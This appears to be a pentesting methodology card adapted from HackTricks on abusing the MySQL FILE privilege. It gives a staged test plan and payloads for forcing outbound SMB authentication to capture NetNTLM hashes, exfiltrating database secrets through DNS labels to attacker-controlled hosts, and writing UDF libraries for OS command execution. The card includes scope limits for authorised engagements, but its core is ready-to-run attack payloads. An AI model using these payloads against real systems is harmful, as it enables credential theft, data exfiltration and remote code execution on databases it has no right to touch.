# MySQL FILE Privilege to Outbound SMB, DNS Exfil, and UDF RCE

`pentesting-web/sql-injection/mysql-injection/mysql-ssrf.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/mysql-injection/mysql-ssrf.md)

> Abuse of MySQL/MariaDB/Percona FILE-privilege file functions (LOAD_FILE, LOAD DATA/XML INFILE) to force outbound SMB auth / credential leak, blind out-of-band data exfiltration via DNS in UNC hostnames, and loadable-function (UDF) library writes that escalate SQLi to native code execution.

## Fire when you see (fingerprints)
- MySQL/MariaDB/Percona backend reachable via SQLi
- FILE privilege granted to the DB account (SHOW GRANTS)
- secure_file_priv empty ("") or set to a directory that permits the target path (NULL disables)
- Windows database host (for SMB/UNC primitives)
- nonempty @@plugin_dir writable by mysqld (for UDF RCE)
- INSERT on mysql system schema (needed to register loadable functions)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* MySQL/MariaDB/Percona reachable via SQLi (arrived from mysql-injection.md) · *do:* SHOW GRANTS for the DB account; SELECT @@global.secure_file_priv · *expect:* FILE privilege present AND secure_file_priv empty ("") or a directory covering the target path (NULL = disabled → fail) · *→* pass: P1 · fail: FILE primitive absent, stop.
- [P0.2] stand up controlled attacker infra — SMB listener/Responder (445) + an authoritative DNS zone you own for the oob domain; proxy on; baseline the injection request.

**P1 · Surface mapping**
- [P1.1] *do:* fingerprint DB host OS (@@version_compile_os, path separators in errors) · *expect:* Windows → SMB/UNC + NetNTLM primitives live; Linux → LOAD_FILE read + DNS-in-UNC only, no SMB creds.
- [P1.2] *do:* SELECT @@plugin_dir; test INSERT on the mysql system schema · *expect:* writable plugin_dir + register privilege = UDF-RCE preconditions (gate for P5).

**P2 · Detection probes**
- [P2.1] *trigger:* FILE priv (P0.1) · *do:* LOAD_FILE('C:\\Windows\\win.ini') (Win) or LOAD_FILE('/etc/hostname') (Linux) · *expect:* file contents in response = server-side read confirmed · *→* pass: P3 · fail: secure_file_priv blocks path, P2.2.
- [P2.2] *trigger:* Windows host · *do:* LOAD_FILE('\\\\<you>\\share\\x') · *expect:* inbound DNS lookup + TCP/445 connect at your listener · *→* pass: P3. *note:* a DNS hit proves name resolution only, NOT successful SMB auth.

**P3 · Confirmation**
- [P3.1] *do:* LOAD_FILE a UNC whose hostname carries a unique per-try random tag, fired only through the injected param (baseline request carries none) · *expect:* exactly that tag arrives at your DNS/SMB listener · *→* pass: P4. Unique tag = this server fetched it (not a cache or another client).

**P4 · Exploitation ladder**
- [P4.1] *trigger:* SMB connect seen (P2.2) · *do:* let Responder complete the NTLM handshake · *expect:* NetNTLMv2 challenge-response for the mysqld service account captured · *→* P4.2. *floor:* capture ONE hash, STOP; crack offline on your own kit — no relay against production.
- [P4.2] *trigger:* SQL response is NULL-only / blind · *do:* DNS-label OOB exfil — 24-byte hex chunks, p01/p25 tags, fresh random tag per retry (use Payloads block) · *expect:* ordered hex labels at your DNS; decode in order · *→* P4.3. *floor:* exfil ONE record (prefer a controlled/test row); one decoded value proves it — STOP; third-party PII → stop at one redacted.
- [P4.3] *do:* LOAD_FILE an arbitrary server-side file within secure_file_priv · *expect:* one sensitive config file read · *→* P5. *floor:* one file, no secret-store sweep.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* ALL UDF preconditions met (P1.2) and OS permits mysqld to load · *do:* SELECT 0x<lib> INTO DUMPFILE @@plugin_dir/lib.so, then CREATE FUNCTION … SONAME (lib_mysqludf_sys) · *expect:* native command exec as mysqld (benign id/whoami) · *→* ceiling = RCE. *floor:* operator-fires + explicit approval; benign canary command only, no persistence, no destructive action.
- [P5.2] *do:* captured NetNTLM → offline crack or relay for lateral movement · *expect:* reuse path · *→* REFERENCE only unless operator fires; crack offline. Chain: reached from mysql-injection.md; parallels the postgres NTLM card.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture SHOW GRANTS + secure_file_priv/plugin_dir, LOAD_FILE req/resp, Responder log + listener pcap with timestamp, DNS query log, one decoded record (redacted), UDF command output if fired. Run the 8-gate. Severity = ceiling actually shown (file read / OOB leak < NetNTLM capture < UDF RCE).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. secure_file_priv=NULL, 445 egress-filtered, plugin_dir read-only) + evidence ref to this card's Live results and engagement memory — refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique per-try token arriving at your DNS/SMB listener, fired ONLY through the injected `LOAD_FILE`/`LOAD DATA` UNC (baseline carries none) — the token proves THIS DB host resolved/connected, not a cache or another client. File-read rung: a benign OS file returned verbatim in the SQL response. NetNTLM rung: the inbound SMB handshake carrying the `mysqld` service-account challenge-response (a bare DNS/connect hit is reachability only, NOT auth). UDF-RCE rung: a benign per-OS command marker.
- **Success shapes:** file read gated by FILE priv + `secure_file_priv` (`""` = no restriction, a directory = confined, `NULL` = disabled → unreached) — `LOAD_FILE('C:\\Windows\\win.ini')` (Win) / `LOAD_FILE('/etc/hostname')` (Linux) returns bytes; DNS OOB (any OS with outbound resolution) — the encoded hostname label (`<tag>-p01-<hex24>.oob…`) appears at your authoritative DNS even when the SQL response is NULL, fresh random tag per retry defeats resolver caches; SMB/NetNTLM (Windows only) — inbound TCP/445 + NetNTLMv2 for the `mysqld` account via `LOAD_FILE('\\\\<you>\\share\\x')` or stacked non-`LOCAL` `LOAD DATA`/`LOAD XML INFILE` to a literal UNC (never add `LOCAL` — that is the client-side primitive); UDF RCE (ALL of: writable lib + write reaching `@@plugin_dir` + `INSERT` on the `mysql` schema to register + OS permits load) — `SELECT 0x<lib> INTO DUMPFILE '<plugin_dir>/lib.so'` then `CREATE FUNCTION … SONAME` → benign `id`/`whoami`. Reject a DNS/connect hit read as NetNTLM auth; `secure_file_priv=NULL` / 445 egress-filtered / read-only `plugin_dir` = blocked-by-control/unreached, not a refute.
- **Benign proof (floor):** one unique-token callback OR one benign file (`win.ini`/`hostname`) then STOP; NetNTLM = capture ONE hash, no relay/crack at prod; DNS exfil = one decoded record (prefer a controlled/test row), stop-on-third-party-PII at one redacted; UDF RCE = operator-fires + explicit approval, one benign canary command, no persistence/destruction.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: outbound-only DNS/HTTP callback = Medium; server-side file read or a cred-bearing OOB leak = High; NetNTLM challenge captured = High; UDF command output observed = Critical; scored at the rung shown (Windows / FILE / `secure_file_priv` / `plugin_dir` preconditions recorded separately).
- **Fallback:** clean deterministic oracle (unique-token OOB callback / benign file returned verbatim / per-OS command marker).

**Dedup:** per-input · key = {injection route-template × the FILE-function param reaching the LOAD_FILE/UNC primitive} — each injection sink is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- SELECT @@global.secure_file_priv; SELECT @@plugin_dir; SHOW GRANTS;
- SELECT LOAD_FILE('C:\\Windows\\win.ini') to confirm file read
- Point LOAD_FILE at an attacker UNC share and watch for inbound SMB auth (port 445) / DNS resolution
- A DNS hit proves name resolution, not successful SMB access


## Exploitation
- LOAD_FILE('\\\\attacker.example\\share\\file') forces the Windows host to attempt SMB auth to attacker (credential/NetNTLM leak)
- Blind OOB: encode selected data into the server component of a UNC path so Windows resolves it via DNS, carrying output even when SQL response is NULL
- Hex-encode fixed-size byte chunks (24 bytes) as DNS labels, use a random request tag + chunk id (p01/p25/p49...), hex-decode observed labels in order
- Stacked LOAD DATA INFILE / LOAD XML INFILE (non-LOCAL) make the server open a literal UNC path for reachability/SMB checks
- UDF RCE: SELECT 0x<hexlib> INTO DUMPFILE '<plugin_dir>/lib.so', then CREATE FUNCTION ... SONAME to register and invoke native code (e.g. lib_mysqludf_sys for OS command exec)


## Escalation
- Outbound SMB auth => NetNTLM challenge-response capture => offline crack / relay
- LOAD_FILE arbitrary server-side file read (within secure_file_priv)
- UDF chain => native code / OS command execution as the mysqld account


## Bypasses
- Encode exfil data into UNC hostname so DNS carries output past a NULL-only SQL response
- Change random DNS tag on every retry to defeat client and recursive resolver caching


## Payloads
```
SELECT LOAD_FILE('\\\\attacker.example\\share\\file')
SELECT LOAD_FILE(CONCAT('\\\\','r7f3-p01-',LOWER(HEX(SUBSTRING(CAST(IFNULL((SELECT secret FROM app.users LIMIT 1),'') AS BINARY),1,24))),'.oob.example','\\share\\x'))
LOAD DATA INFILE '\\\\attacker.example\\share\\probe.txt' INTO TABLE app.import_probe
SELECT 0x<hex-encoded-library> INTO DUMPFILE '<plugin_dir>/library_name.so'
```


## Tools
- sqlmap --dns-domain oob.example (blind DNS exfil)
- sqlmap --udf-inject --shared-lib
- lib_mysqludf_sys
- Responder / SMB listener for credential capture


## Notes
- Better described as an outbound SMB/credential-leak primitive than general SSRF: destination port (445) is not freely selectable and it is not arbitrary HTTP
- Do NOT add LOCAL to LOAD DATA/XML; LOCAL makes the MySQL client read the file (different, client-side primitive)
- UDF RCE requires ALL: writable lib + write reaching @@plugin_dir + register privilege + OS permits mysqld to load it
- plugin_dir enforcement introduced in MySQL 5.0.67; older/empty-var releases search dynamic-linker directories


## Related
- pentesting-web/sql-injection/README.md#out-of-band-exploitation
- network-services-pentesting/pentesting-mysql.md#mysql-file-rce
- pentesting-web/sql-injection/postgresql-injection (NTLM challenge disclosure parallel)
